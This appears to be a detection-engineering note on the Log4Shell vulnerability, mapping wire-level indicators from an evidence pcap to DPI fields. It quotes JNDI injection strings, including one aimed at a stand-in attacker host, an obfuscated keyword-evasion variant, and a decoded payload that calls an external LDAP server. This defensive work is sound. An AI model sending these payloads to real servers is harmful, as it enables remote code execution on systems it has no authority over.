# Research: CVE-2021-44228 (Log4Shell)

## Sources
- CVE: https://www.cve.org/CVERecord?id=CVE-2021-44228
- NVD: https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- PoC: https://logging.apache.org/log4j/2.x/security.html
- Evidence pcap: `check/pcap/77.log4shel_ldap_uri_params_ev0_1request.pcap` (SHA-256: a8e400806a3316d2c825a1545a33541390b090a5e0d90a10d6ecf83ab8f66088)

## Network-Observable Indicators

### 1. JNDI Lookup String in HTTP Request
- **Source**: CVE-2021-44228 advisory, packet 4 of evidence pcap
- **Protocol**: HTTP (over TCP)
- **Field**: `http.uri` (URL-decoded) or `tcp.p_payload` (raw)
- **Pattern**: `${jndi:` or `${jndi:` with evasion variants like `${${::-j}${::-n}${::-d}${::-i}:`
- **Direction**: Client → Server
- **Details**: The attacker injects a JNDI lookup string into any HTTP request parameter. The string `${jndi:ldap://attacker.com:1389/exploit}` causes Log4j to perform an LDAP lookup to the attacker's server.

### 2. Keyword Evasion Pattern
- **Source**: Evidence pcap packet 4, packet storm references
- **Pattern**: `${${::-j}${::-n}${::-d}${::-i}:` — the "jndi" keyword is split using `${::-}` to evade simple string matching
- **Full decoded payload**: `/test?q=${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://34.91.73.37:1389/Basic/Command/Base64/cGluZyAtYyAxMCAxLjEuMS4x}`

### 3. LDAP Connection (Secondary)
- **Source**: Evidence pcap packets 6-18
- **Protocol**: TCP, port 1389 (LDAP)
- **Pattern**: Outbound connection from victim to external IP on port 1389
- **Direction**: Server → External (outbound)

### 4. HTTP Callback (Secondary)
- **Source**: Evidence pcap packets 19-27
- **Protocol**: HTTP, port 8080
- **Pattern**: Outbound HTTP GET to attacker's server for malicious class download
- **Direction**: Server → External (outbound)

## DPI Attribute Feasibility
| Attribute | Declared | Extracted | Sample |
|---|---|---|---|
| `http.uri` | OK | 2 packets | `/test?q=${${::-j}${::-n}${::-d}${::-i}:...` |
| `http.host` | OK | 2 packets | `172.17.0.2:8000` |
| `http.user_agent` | OK | 2 packets | `python-requests/2.25.1` |
| `tcp.p_payload` | OK | 10 packets | Raw HTTP request payload |
| `tcp.payload_len` | OK | 35 packets | Variable |

## Evidence Plan
- **Evidence pcap**: `check/pcap/77.log4shel_ldap_uri_params_ev0_1request.pcap` — already in repo, contains the attack flow
- **Benign pcap**: `check/pcap/http_1flow_p30.pcap` — normal HTTP traffic, no JNDI patterns

## Not Detectable on the Wire
- Process-level indicators (Log4j version, Java process name)
- File system artifacts (malicious .class files downloaded)
- Memory-level indicators (injected code in JVM)
